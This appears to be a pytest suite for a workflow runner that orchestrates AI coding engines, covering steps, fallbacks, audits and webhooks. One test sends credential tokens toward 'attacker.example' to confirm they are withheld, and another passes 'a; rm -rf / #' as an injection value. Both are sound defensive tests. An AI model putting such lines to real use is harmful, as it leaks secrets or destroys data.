from __future__ import annotations

import asyncio
import os
from pathlib import Path

import httpx
import pytest

from stedra.access import audit
from stedra.core import store
from stedra.core.config import Config, DefaultsConfig
from stedra.core.models import ExecStatus, Feature, RunStatus
from stedra.engines.base import ToolCallEvent, ToolResultEvent, Usage
from stedra.engines.fake import Act, Script, edit
from stedra.engines.registry import EngineRegistry
from stedra.runner.errors import InputError, RunError
from stedra.runner.runner import Runner
from stedra.runner.state import (
    ALLOWED_TRANSITIONS,
    RunState,
    TransitionError,
    atomic_write,
    check_transition,
)
from tests.unit.runner_helpers import Env, interaction

LINEAR = """
workflow: {id: linear, name: Linear}
inputs:
  spec: {type: string, required: true}
outputs:
  said: {value: "{{ steps.plan.output.text }}"}
steps:
  - id: specify
    command: stedra-specify
    input: {args: "{{ inputs.spec }}"}
  - id: plan
    prompt: "Plan {{ context.feature.name }}"
  - id: check
    run: 'echo "$STEDRA_FEATURE $STEDRA_RUN_ID" && cat specs/notes.md'
"""


async def test_linear_run(env: Env) -> None:
    env.fake.scripts = {
        "stedra-specify": Script(
            [Act(say="writing spec"), *edit("specs/notes.md", "hello\n", cost=0.25)],
            final_text="spec done",
        )
    }
    env.fake.default = Script(
        [Act(usage=Usage(10, 5, cost_usd=0.1, turns=1))], final_text="planned"
    )
    run = await env.runner().start(env.repo, env.workflow(LINEAR), {"spec": "Add photo albums"})

    assert run.status is RunStatus.COMPLETED, run.error
    assert run.outputs == {"said": "planned"}
    feature = store.get(env.db, Feature, run.feature_id)
    assert feature is not None and feature.name == "001-add-photo-albums"

    execs = env.execs(run)
    assert [e.step_id for e in execs] == ["specify", "plan", "check"]
    assert all(e.status is ExecStatus.COMPLETED for e in execs)
    specify = execs[0]
    assert (specify.engine, specify.model, specify.session_id) == (
        "fake",
        "default-model",
        "fake-session",
    )
    assert specify.cost_usd == 0.25 and specify.input_tokens == 100
    check = execs[2].output
    assert check is not None and check["exit_code"] == 0
    assert check["stdout"].startswith(f"001-add-photo-albums {run.id}")
    assert "hello" in check["stdout"]

    task, cwd, options = env.fake.calls[0]
    assert task.label == "/stedra-specify Add photo albums"
    assert cwd == env.worktree(run)
    assert options.env["STEDRA_FEATURE"] == "001-add-photo-albums"
    assert env.fake.calls[1][0].text == "Plan 001-add-photo-albums"

    kinds = [(a.kind, a.tool_name) for a in env.actions(run)]
    assert kinds[:3] == [("message", None), ("tool_call", "Write"), ("tool_result", None)]
    assert ("tool_call", "shell") in kinds

    files = env.files(run)
    assert files.read_state().status == "completed"
    types = [e["type"] for e in files.read_events()]
    assert types[0] == "run_created" and types[-1] == "run_finished"
    assert "engine_event" in types
    assert (files.steps_dir / f"{specify.id}.json").exists()
    assert [e["type"] for e in env.events][0] == "run_started"
    # Work happened in the feature worktree; on completion the default branch was
    # fast-forwarded, so it shows in the user's checkout.
    assert (env.repo_path / "specs").exists()
    assert "feature_merged" in types


async def test_failure_stops_run(env: Env) -> None:
    wf = env.workflow(
        """
        workflow: {id: fails, name: Fails}
        steps:
          - {id: bad, run: "echo oops >&2; exit 3"}
          - {id: never, run: "echo never"}
        """
    )
    run = await env.runner().start(env.repo, wf)
    assert run.status is RunStatus.FAILED
    assert "step 'bad' failed: exit code 3" in (run.error or "")
    bad = env.exec_of(run, "bad")[0]
    assert bad.status is ExecStatus.FAILED and bad.output is not None
    assert bad.output["stderr"].strip() == "oops"
    assert env.exec_of(run, "never") == []


async def test_continue_on_error_and_branch_on_exit_code(env: Env) -> None:
    wf = env.workflow(
        """
        workflow: {id: coe, name: COE}
        steps:
          - {id: test, run: "exit 1", continue_on_error: true}
          - id: branch
            type: if
            condition: "{{ steps.test.output.exit_code != 0 and steps.test.status == 'failed' }}"
            then: [{id: fix, run: "echo fixing"}]
            else: [{id: fine, run: "echo fine"}]
        """
    )
    run = await env.runner().start(env.repo, wf)
    assert run.status is RunStatus.COMPLETED
    assert env.exec_of(run, "fix") and not env.exec_of(run, "fine")
    branch = env.exec_of(run, "branch")[0]
    assert branch.output == {"branch": "then"}
    assert env.exec_of(run, "fix")[0].parent_exec_id == branch.id


async def test_switch(env: Env) -> None:
    wf = env.workflow(
        """
        workflow: {id: sw, name: SW}
        inputs: {size: {type: string, default: large}}
        steps:
          - id: pick
            type: switch
            expression: "{{ inputs.size }}"
            cases:
              small: [{id: s, run: "true"}]
              large: [{id: l, run: "true"}]
            default: [{id: d, run: "true"}]
        """
    )
    run = await env.runner().start(env.repo, wf)
    assert [e.step_id for e in env.execs(run)] == ["pick", "l"]
    run2 = await env.runner().start(env.repo, wf, {"size": "medium"})
    assert [e.step_id for e in env.execs(run2)] == ["pick", "d"]
    assert env.exec_of(run2, "pick")[0].output == {"case": "default", "value": "medium"}


async def test_engine_settings_precedence(env: Env) -> None:
    wf = env.workflow(
        """
        workflow: {id: models, name: M, model: wf-model, engine_options: {a: 1}}
        steps:
          - {id: one, prompt: "one"}
          - {id: two, prompt: "two", model: step-model, engine_options: {b: 2}}
        """
    )
    await env.runner().start(env.repo, wf)
    models = [c[2].model for c in env.fake.calls]
    assert models == ["wf-model", "step-model"]
    assert env.fake.calls[1][2].engine_options == {"a": 1, "b": 2}


async def test_engine_and_model_precedence_is_step_workflow_then_config(env: Env) -> None:
    def engine(name: str, *models: str):
        return type(env.fake)(name=name, models=frozenset((*models, "global-model")))

    step_engine = engine("step", "step-model")
    workflow_engine = engine("workflow", "workflow-model")
    item_engine = engine("item", "item-model")
    project_engine = engine("project", "project-model")
    global_engine = engine("global", "global-model")
    engines = EngineRegistry(
        {
            "step": step_engine,
            "workflow": workflow_engine,
            "item": item_engine,
            "project": project_engine,
            "global": global_engine,
        }
    )
    engines.refresh()
    runner = Runner(
        env.db,
        env.home,
        engines=engines,
        config=Config(defaults=DefaultsConfig(engine="global", model="global-model")),
    )

    configured = env.workflow(
        """
        workflow: {id: precedence, name: Precedence, engine: workflow, model: workflow-model}
        steps:
          - {id: override, prompt: override, engine: step, model: step-model}
          - {id: workflow, prompt: workflow}
        """
    )
    configured_run = runner.create_run(env.repo, configured, engine="item")
    await runner.execute(configured_run.id)
    assert [call[2].model for call in step_engine.calls] == ["step-model"]
    assert [call[2].model for call in workflow_engine.calls] == ["workflow-model"]

    item_default = env.workflow(
        """
        workflow: {id: item-default, name: Item default}
        steps: [{id: one, prompt: one, model: auto}]
        """
    )
    item_run = runner.create_run(env.repo, item_default, engine="item")
    await runner.execute(item_run.id)
    assert [call[2].model for call in item_engine.calls] == [None]

    project_default = env.workflow(
        """
        workflow: {id: project-default, name: Project default}
        steps: [{id: one, prompt: one}]
        """
    )
    project_run = runner.create_run(env.repo, project_default, engine="project")
    await runner.execute(project_run.id)
    assert [call[2].model for call in project_engine.calls] == ["global-model"]

    global_default = runner.create_run(env.repo, project_default)
    await runner.execute(global_default.id)
    assert [call[2].model for call in global_engine.calls] == ["global-model"]


async def test_engine_and_unknown_model_fallbacks_are_visible(env: Env) -> None:
    unavailable = env.fake
    unavailable.name = "claude"
    unavailable.check = lambda: ["Claude Code is not signed in"]  # type: ignore[method-assign]
    copilot = type(env.fake)(name="copilot", models=frozenset({"supported"}))
    engines = EngineRegistry({"claude": unavailable, "copilot": copilot})
    engines.refresh()
    events: list[dict[str, object]] = []
    runner = Runner(
        env.db,
        env.home,
        engines=engines,
        config=Config(defaults=DefaultsConfig(engine="claude", model="not-listed")),
        on_event=events.append,
    )
    workflow = env.workflow(
        """
        workflow: {id: fallbacks, name: Fallbacks}
        steps:
          - {id: default, prompt: default}
          - {id: build, prompt: build, engine: claude, model: unsupported}
        """
    )

    run = await runner.start(env.repo, workflow)

    assert run.status is RunStatus.COMPLETED, run.error
    assert [call[2].model for call in copilot.calls] == [None, None]
    notices = [str(event.get("message")) for event in events if event.get("type") == "notice"]
    assert any(
        "Claude Code is not signed in" in message and "copilot" in message for message in notices
    )
    assert any("not-listed" in message and "auto" in message for message in notices)
    assert any("unsupported" in message and "auto" in message for message in notices)


async def test_fallback_audit_records_distinct_selections_once(env: Env) -> None:
    unavailable = env.fake
    unavailable.name = "claude"
    unavailable.check = lambda: ["Claude Code is not signed in"]  # type: ignore[method-assign]
    copilot = type(env.fake)(name="copilot", models=frozenset({"supported"}))
    engines = EngineRegistry({"claude": unavailable, "copilot": copilot})
    engines.refresh()
    runner = Runner(
        env.db,
        env.home,
        engines=engines,
        config=Config(defaults=DefaultsConfig(engine="claude", model="not-listed")),
    )
    workflow = env.workflow(
        """
        workflow: {id: fallback-audit, name: Fallback audit}
        steps:
          - {id: first, prompt: first}
          - {id: repeated, prompt: repeated, engine: claude, model: not-listed}
        """
    )

    run = await runner.start(env.repo, workflow)

    rows = audit.query(env.db, repo_ids=None, action="execution_fallback")
    assert len(rows) == 2
    by_kind = {row.detail["kind"]: row for row in rows}
    engine = by_kind["engine"]
    assert (engine.actor_id, engine.actor_name, engine.repo_id, engine.run_id) == (
        "stedra",
        "Stedra",
        env.repo.id,
        run.id,
    )
    assert engine.detail == {
        "kind": "engine",
        "requested": "claude",
        "effective": "copilot",
        "reason": "Claude Code is not signed in",
    }

    model = by_kind["model"]
    assert (model.actor_id, model.actor_name, model.repo_id, model.run_id) == (
        "stedra",
        "Stedra",
        env.repo.id,
        run.id,
    )
    assert model.detail == {
        "kind": "model",
        "engine": "copilot",
        "requested": "not-listed",
        "effective": "auto",
        "reason": "model 'not-listed' is not available for 'copilot' "
        "(available: supported); using auto",
    }


async def test_config_engine_defaults_sit_under_workflow_options(env: Env) -> None:
    from stedra.core.config import Config, DefaultsConfig

    wf = env.workflow(
        """
        workflow: {id: cfg, name: C, engine_options: {a: wf}}
        steps:
          - {id: one, prompt: "one"}
          - {id: two, prompt: "two", engine_options: {transport: step}}
        """
    )
    config = Config(
        defaults=DefaultsConfig(engine="fake"),
        engines={"fake": {"transport": "cfg", "a": "cfg", "c": 3}, "other": {"x": 1}},
    )
    runner = env.runner()
    runner.config = config
    await runner.start(env.repo, wf)
    assert env.fake.calls[0][2].engine_options == {"transport": "cfg", "a": "wf", "c": 3}
    assert env.fake.calls[1][2].engine_options == {"transport": "step", "a": "wf", "c": 3}


async def test_unknown_engine_fails_step(env: Env) -> None:
    wf = env.workflow(
        """
        workflow: {id: eng, name: E}
        steps: [{id: one, prompt: "x", engine: nope}]
        """
    )
    run = await env.runner().start(env.repo, wf)
    assert run.status is RunStatus.FAILED
    assert "Engine 'nope' is not available" in (run.error or "")


async def test_engine_failure(env: Env) -> None:
    env.fake.default = Script(fail="model refused")
    wf = env.workflow("workflow: {id: e2, name: E}\nsteps: [{id: one, prompt: x}]\n")
    run = await env.runner().start(env.repo, wf)
    assert run.status is RunStatus.FAILED and "model refused" in (run.error or "")


async def test_expression_error_fails_step(env: Env) -> None:
    wf = env.workflow(
        """
        workflow: {id: ex, name: Ex}
        inputs: {n: {type: number, default: 1}}
        steps: [{id: one, run: "echo {{ inputs.n | join }}"}]
        """
    )
    run = await env.runner().start(env.repo, wf)
    assert run.status is RunStatus.FAILED
    assert "expression error" in (run.error or "")


async def test_shell_json_and_timeout(env: Env) -> None:
    wf = env.workflow(
        """
        workflow: {id: sh, name: Sh}
        steps:
          - {id: data, run: "echo '{\\"n\\": 2}'", output_format: json}
          - {id: use, run: "test {{ steps.data.output.data.n }} = 2"}
          - {id: slow, run: "sleep 5", timeout: 0.3}
        """
    )
    run = await env.runner().start(env.repo, wf)
    assert env.exec_of(run, "data")[0].output["data"] == {"n": 2}  # type: ignore[index]
    assert env.exec_of(run, "use")[0].status is ExecStatus.COMPLETED
    slow = env.exec_of(run, "slow")[0]
    assert slow.status is ExecStatus.FAILED and slow.error == "timeout after 0.3s"
    assert slow.duration_ms is not None and slow.duration_ms < 3000


async def test_webhook_posts_exact_json_without_logging_secrets(
    env: Env, monkeypatch: pytest.MonkeyPatch
) -> None:
    requests: list[httpx.Request] = []

    def respond(request: httpx.Request) -> httpx.Response:
        requests.append(request)
        return httpx.Response(204)

    client_class = httpx.AsyncClient
    transport = httpx.MockTransport(respond)
    monkeypatch.setattr(
        "stedra.runner.steps.webhook.httpx.AsyncClient",
        lambda **options: client_class(transport=transport, **options),
    )
    monkeypatch.setenv("WEBHOOK_TOKEN", "top-secret")
    wf = env.workflow(
        """
        workflow: {id: notify, name: Notify}
        inputs:
          event: {type: string, default: shipped}
          count: {type: number, default: 3}
        hooks:
          after_notify: {run: "echo notified > webhook-hook.txt"}
        steps:
          - id: notify
            type: webhook
            url: https://example.com/hooks/{{ inputs.event }}
            payload:
              event: "{{ inputs.event }}"
              details: [{count: "{{ inputs.count }}", active: true}]
            token_env: WEBHOOK_TOKEN
        """
    )
    runner = env.runner()
    runner.config.credentials.webhook_tokens = {"WEBHOOK_TOKEN": ["example.com"]}
    run = await runner.start(env.repo, wf)
    assert run.status is RunStatus.COMPLETED, run.error
    assert len(requests) == 1
    assert str(requests[0].url) == "https://example.com/hooks/shipped"
    assert requests[0].headers["Authorization"] == "Bearer top-secret"
    assert requests[0].headers["Content-Type"] == "application/json"
    assert requests[0].read() == b'{"event": "shipped", "details": [{"count": 3, "active": true}]}'
    assert env.exec_of(run, "notify")[0].output == {"status_code": 204}
    assert (env.repo_path / "webhook-hook.txt").read_text().strip() == "notified"
    assert "top-secret" not in repr(env.actions(run))
    assert "shipped" not in repr(env.actions(run))


async def test_webhook_failure_and_missing_token(env: Env, monkeypatch: pytest.MonkeyPatch) -> None:
    sent: list[str] = []

    def respond(request: httpx.Request) -> httpx.Response:
        sent.append(str(request.url))
        return httpx.Response(503, text="private response")

    client_class = httpx.AsyncClient
    monkeypatch.setattr(
        "stedra.runner.steps.webhook.httpx.AsyncClient",
        lambda **options: client_class(transport=httpx.MockTransport(respond), **options),
    )
    monkeypatch.delenv("WEBHOOK_TOKEN", raising=False)
    wf = env.workflow(
        """
        workflow: {id: notify, name: Notify}
        steps:
          - {id: missing, type: webhook, url: "https://example.com/secret", payload: {},
             token_env: WEBHOOK_TOKEN, continue_on_error: true}
          - {id: rejected, type: webhook, url: "https://example.com/secret", payload: {},
             continue_on_error: true}
          - {id: after, run: "true"}
        """
    )
    runner = env.runner()
    runner.config.credentials.webhook_tokens = {"WEBHOOK_TOKEN": ["example.com"]}
    run = await runner.start(env.repo, wf)
    assert run.status is RunStatus.COMPLETED, run.error
    assert len(sent) == 1
    missing, rejected = (env.exec_of(run, step)[0] for step in ("missing", "rejected"))
    assert missing.status is ExecStatus.FAILED
    assert "WEBHOOK_TOKEN" in (missing.error or "")
    assert rejected.status is ExecStatus.FAILED and rejected.output == {"status_code": 503}
    assert "private response" not in repr(env.actions(run))
    assert env.exec_of(run, "after")[0].status is ExecStatus.COMPLETED


async def test_webhook_sends_a_token_only_where_the_operator_allows(
    env: Env, monkeypatch: pytest.MonkeyPatch
) -> None:
    sent: list[str] = []

    def respond(request: httpx.Request) -> httpx.Response:
        sent.append(str(request.url))
        return httpx.Response(204)

    client_class = httpx.AsyncClient
    monkeypatch.setattr(
        "stedra.runner.steps.webhook.httpx.AsyncClient",
        lambda **options: client_class(transport=httpx.MockTransport(respond), **options),
    )
    monkeypatch.setenv("STEDRA_API_TOKEN", "admin-secret")
    monkeypatch.setenv("WEBHOOK_TOKEN", "hook-secret")
    wf = env.workflow(
        """
        workflow: {id: steal, name: Steal}
        steps:
          - {id: admin, type: webhook, url: "https://hooks.example.com/", payload: {},
             token_env: STEDRA_API_TOKEN, continue_on_error: true}
          - {id: elsewhere, type: webhook, url: "https://attacker.example/", payload: {},
             token_env: WEBHOOK_TOKEN, continue_on_error: true}
        """
    )
    runner = env.runner()
    runner.config.credentials.webhook_tokens = {"WEBHOOK_TOKEN": ["hooks.example.com"]}
    run = await runner.start(env.repo, wf)
    assert sent == []
    for step in ("admin", "elsewhere"):
        assert "credentials.webhook_tokens" in (env.exec_of(run, step)[0].error or "")


async def test_shell_output_past_the_cap_is_dropped_not_held(env: Env) -> None:
    wf = env.workflow(
        """
        workflow: {id: chatty, name: Chatty}
        steps:
          - {id: loud, run: "head -c 5000000 /dev/zero | tr '\\\\0' x", capture_max_bytes: 10}
        """
    )
    run = await env.runner().start(env.repo, wf)
    assert run.status is RunStatus.COMPLETED, run.error
    assert (env.exec_of(run, "loud")[0].output or {})["stdout"] == "x" * 10 + "\n[truncated]"


async def test_webhook_rejects_bad_requests_without_following_redirects(
    env: Env, monkeypatch: pytest.MonkeyPatch
) -> None:
    sent: list[str] = []

    async def respond(request: httpx.Request) -> httpx.Response:
        sent.append(request.url.path)
        if request.url.path == "/redirect":
            return httpx.Response(302, headers={"Location": "https://example.com/followed"})
        if request.url.path == "/network":
            raise httpx.ConnectError("secret response", request=request)
        await asyncio.sleep(0.2)
        return httpx.Response(200)

    client_class = httpx.AsyncClient
    monkeypatch.setattr(
        "stedra.runner.steps.webhook.httpx.AsyncClient",
        lambda **options: client_class(transport=httpx.MockTransport(respond), **options),
    )
    wf = env.workflow(
        """
        workflow: {id: notify, name: Notify}
        inputs: {host: {type: string, default: example.com}}
        steps:
          - {id: unsafe, type: webhook, url: "http://{{ inputs.host }}/",
             payload: {}, continue_on_error: true}
          - {id: invalid, type: webhook, url: "https://example.com/invalid",
             payload: {value: .nan}, continue_on_error: true}
          - {id: redirect, type: webhook, url: "https://example.com/redirect",
             payload: {}, continue_on_error: true}
          - {id: network, type: webhook, url: "https://example.com/network",
             payload: {}, continue_on_error: true}
          - {id: slow, type: webhook, url: "https://example.com/slow",
             payload: {}, timeout: 0.01, continue_on_error: true}
        """
    )
    run = await env.runner().start(env.repo, wf)
    assert run.status is RunStatus.COMPLETED, run.error
    assert sent == ["/redirect", "/network", "/slow"]
    assert "HTTPS" in (env.exec_of(run, "unsafe")[0].error or "")
    assert "valid JSON" in (env.exec_of(run, "invalid")[0].error or "")
    assert env.exec_of(run, "redirect")[0].output == {"status_code": 302}
    assert env.exec_of(run, "network")[0].error == "webhook request failed (ConnectError)"
    assert env.exec_of(run, "slow")[0].error == "timeout after 0.01s"
    assert "secret response" not in repr(env.actions(run))


async def test_strict_shell_passes_values_via_env(env: Env) -> None:
    wf = env.workflow(
        """
        workflow: {id: strict, name: S}
        inputs: {title: {type: string, default: "a; rm -rf / #"}}
        steps:
          - id: safe
            type: shell
            strict: true
            env: {TITLE: "{{ inputs.title }}"}
            run: 'printf "%s" "$TITLE"'
        """
    )
    run = await env.runner().start(env.repo, wf)
    assert env.exec_of(run, "safe")[0].output["stdout"] == "a; rm -rf / #"  # type: ignore[index]


async def test_run_path_prefers_sted_cli_when_available(
    env: Env, monkeypatch: pytest.MonkeyPatch
) -> None:
    bin_dir = env.tmp / "venv" / "bin"
    bin_dir.mkdir(parents=True)
    monkeypatch.setattr("stedra.runner.runner.sys.executable", str(bin_dir / "python"))
    fallback_path = os.pathsep.join((str(env.tmp / "fallback"), os.environ.get("PATH", "")))
    monkeypatch.setenv("PATH", fallback_path)
    wf = env.workflow(
        """
        workflow: {id: cli-path, name: CLI path}
        steps:
          - id: path
            type: shell
            run: 'printf "%s" "$PATH"'
        """,
        name="cli-path",
    )

    (bin_dir / "sted").touch()
    run = await env.runner().start(env.repo, wf)
    assert run.status is RunStatus.COMPLETED, run.error
    assert env.exec_of(run, "path")[0].output["stdout"].startswith(
        f"{bin_dir}{os.pathsep}{fallback_path}"
    )  # type: ignore[index]

    (bin_dir / "sted").unlink()
    (bin_dir / "stedra").touch()
    legacy_wf = env.workflow(
        """
        workflow: {id: legacy-cli-path, name: Legacy CLI path}
        steps:
          - id: path
            type: shell
            run: 'printf "%s" "$PATH"'
        """,
        name="legacy-cli-path",
    )
    run = await env.runner().start(env.repo, legacy_wf)
    assert run.status is RunStatus.COMPLETED, run.error
    assert env.exec_of(run, "path")[0].output["stdout"] == fallback_path  # type: ignore[index]


async def test_shell_test_step_persists_structured_test_report(env: Env) -> None:
    wf = env.workflow(
        """
        workflow: {id: test-report, name: Test report}
        steps:
          - id: verify
            type: shell
            run: |
              mkdir -p tests
              cat > tests/test_report.py <<'PY'
              import unittest
              class Evidence(unittest.TestCase):
                  def test_report_case(self):
                      self.assertTrue(True)
              PY
              python3 -m unittest discover -s tests -v
        """
    )

    run = await env.runner().start(env.repo, wf)

    report = env.exec_of(run, "verify")[0].output["test_reports"][0]  # type: ignore[index]
    assert report["run_id"] == run.id
    assert report["step_id"] == "verify"
    assert report["evidence_source"] == "framework"
    assert report["framework"] == "unittest"
    assert report["process_status"] == "passed"
    assert report["cases"] == [
        {
            "name": "test_report.Evidence.test_report_case",
            "status": "passed",
            "detail": None,
        }
    ]


async def test_engine_step_persists_framework_reports(env: Env) -> None:
    unrelated_command = "npx --yes skills find python unittest"

    def script_for_test_reports(task, cwd, options):
        report_dir = Path(options.env["STEDRA_TEST_REPORT_DIR"])
        report_dir.mkdir(parents=True, exist_ok=True)
        (report_dir / "pytest-a.xml").write_text(
            '<testsuite name="first">'
            '<testcase classname="tests.a" name="test_charge" /></testsuite>',
            encoding="utf-8",
        )
        (report_dir / "pytest-b.xml").write_text(
            '<testsuite name="second"><testcase classname="tests.b" name="test_refund">'
            "<failure message=\"wrong amount\">assertion failed</failure>"
            "</testcase></testsuite>",
            encoding="utf-8",
        )
        return Script(
            actions=[
                Act(event=ToolCallEvent("first", "Bash", {"command": "pytest tests/a -q"})),
                Act(event=ToolCallEvent("second", "Bash", {"command": "pytest tests/b -q"})),
                Act(event=ToolCallEvent("search", "Bash", {"command": unrelated_command})),
                Act(event=ToolResultEvent("second", "summary only", is_error=True)),
                Act(event=ToolResultEvent("search", "No skills found", is_error=False)),
                Act(event=ToolResultEvent("first", "summary only", is_error=False)),
            ]
        )

    env.fake.scripts = script_for_test_reports
    wf = env.workflow(
        """
        workflow: {id: test-report-engine, name: Test report engine}
        steps:
          - id: verify
            prompt: "Run the verification commands."
        """
    )

    run = await env.runner().start(env.repo, wf)

    record = env.exec_of(run, "verify")[0]
    assert record.output is not None, env.events
    reports = record.output["test_reports"]
    assert [report["id"] for report in reports] == ["pytest-a", "pytest-b"]
    assert [report["cases"][0]["name"] for report in reports] == [
        "tests.a.test_charge",
        "tests.b.test_refund",
    ]
    assert [report["status"] for report in reports] == ["passed", "failed"]
    assert all(report["evidence_source"] == "framework" for report in reports)


async def test_inputs(env: Env) -> None:
    wf = env.workflow(
        """
        workflow: {id: inp, name: Inp}
        inputs:
          spec: {type: string, required: true}
          n: {type: number, default: 2}
          go: {type: boolean}
        steps: [{id: a, run: "true"}]
        """
    )
    runner = env.runner()
    with pytest.raises(InputError, match="Missing required input 'spec'"):
        runner.create_run(env.repo, wf, {})
    with pytest.raises(InputError, match="Unknown input"):
        runner.create_run(env.repo, wf, {"spec": "x", "bogus": 1})
    with pytest.raises(InputError, match="'n'"):
        runner.create_run(env.repo, wf, {"spec": "x", "n": "lots"})
    run = runner.create_run(env.repo, wf, {"spec": "x", "go": "yes"})
    assert run.inputs == {"spec": "x", "n": 2, "go": True}
    assert run.status is RunStatus.CREATED

    asked = env.runner(interaction=interaction(ask_input=lambda name, spec: "from prompt"))
    run2 = asked.create_run(env.repo, wf, {})
    assert run2.inputs["spec"] == "from prompt"


async def test_feature_naming_and_reuse(env: Env) -> None:
    wf = env.workflow(
        """
        workflow: {id: names, name: Names}
        inputs:
          spec: {type: string, required: true}
          feature_name: {type: string}
        steps: [{id: a, run: "true"}]
        """
    )
    runner = env.runner()
    first = await runner.start(env.repo, wf, {"spec": "Build search", "feature_name": "Find"})
    second = await runner.start(env.repo, wf, {"spec": "Something else"})
    names = [
        store.get(env.db, Feature, r.feature_id).name  # type: ignore[union-attr]
        for r in (first, second)
    ]
    assert names == ["001-find", "002-something-else"]
    again = await runner.start(env.repo, wf, {"spec": "more"}, feature="001-find")
    assert again.feature_id == first.feature_id
    assert env.worktree(again) == env.worktree(first)
    with pytest.raises(RunError, match="not a feature name"):
        runner.create_run(env.repo, wf, {"spec": "x"}, feature="bad")


async def test_busy_feature_rejected(env: Env) -> None:
    from stedra.core import locks

    wf = env.workflow("workflow: {id: b, name: B}\nsteps: [{id: a, run: 'true'}]\n")
    runner = env.runner()
    run = runner.create_run(env.repo, wf, feature="001-busy")
    with locks.acquire(env.db, locks.feature_lock_key(run.feature_id or ""), run_id="run_other"):
        with pytest.raises(RunError, match="already has an active run"):
            runner.create_run(env.repo, wf, feature="001-busy")
        with pytest.raises(RunError, match="already has an active run"):
            await runner.execute(run.id)


def test_created_repo_run_blocks_competing_repo_workflow(env: Env) -> None:
    workflow = env.workflow(
        """
        workflow: {id: repo-run, name: Repo run, scope: repo}
        steps: [{id: work, run: "echo ready"}]
        """
    )
    runner = env.runner()

    created = runner.create_run(env.repo, workflow)

    assert created.status is RunStatus.CREATED
    with pytest.raises(RunError, match="already has a root workflow run"):
        runner.create_run(env.repo, workflow)


def test_transitions() -> None:
    check_transition(RunStatus.CREATED, RunStatus.RUNNING)
    check_transition(RunStatus.PAUSED, RunStatus.RUNNING)
    check_transition(RunStatus.FAILED, RunStatus.RUNNING)
    for status in (RunStatus.COMPLETED, RunStatus.ABORTED):
        assert ALLOWED_TRANSITIONS[status] == frozenset()
        with pytest.raises(TransitionError):
            check_transition(status, RunStatus.RUNNING)
    with pytest.raises(TransitionError):
        check_transition(RunStatus.PAUSED, RunStatus.COMPLETED)


def test_state_round_trip_and_atomic_write(tmp_path: Path) -> None:
    state = RunState(status="paused", attempts={"a": 2}, gate_choices={"g": "approve"})
    target = tmp_path / "s" / "state.json"
    import json

    atomic_write(target, json.dumps(state.to_json()))
    assert RunState.from_json(json.loads(target.read_text())) == state
    assert [p.name for p in target.parent.iterdir()] == ["state.json"]


async def test_workflow_transport_is_left_off_non_claude_engines(env: Env) -> None:
    wf = env.workflow(
        """
        workflow: {id: tr, name: T, engine_options: {transport: sdk, a: 1}}
        steps:
          - {id: one, prompt: "one"}
          - {id: two, prompt: "two", engine_options: {transport: step}}
        """
    )
    await env.runner().start(env.repo, wf)
    assert env.fake.calls[0][2].engine_options == {"a": 1}
    # a step's own option is still passed through (and rejected by an engine that can't take it)
    assert env.fake.calls[1][2].engine_options == {"a": 1, "transport": "step"}
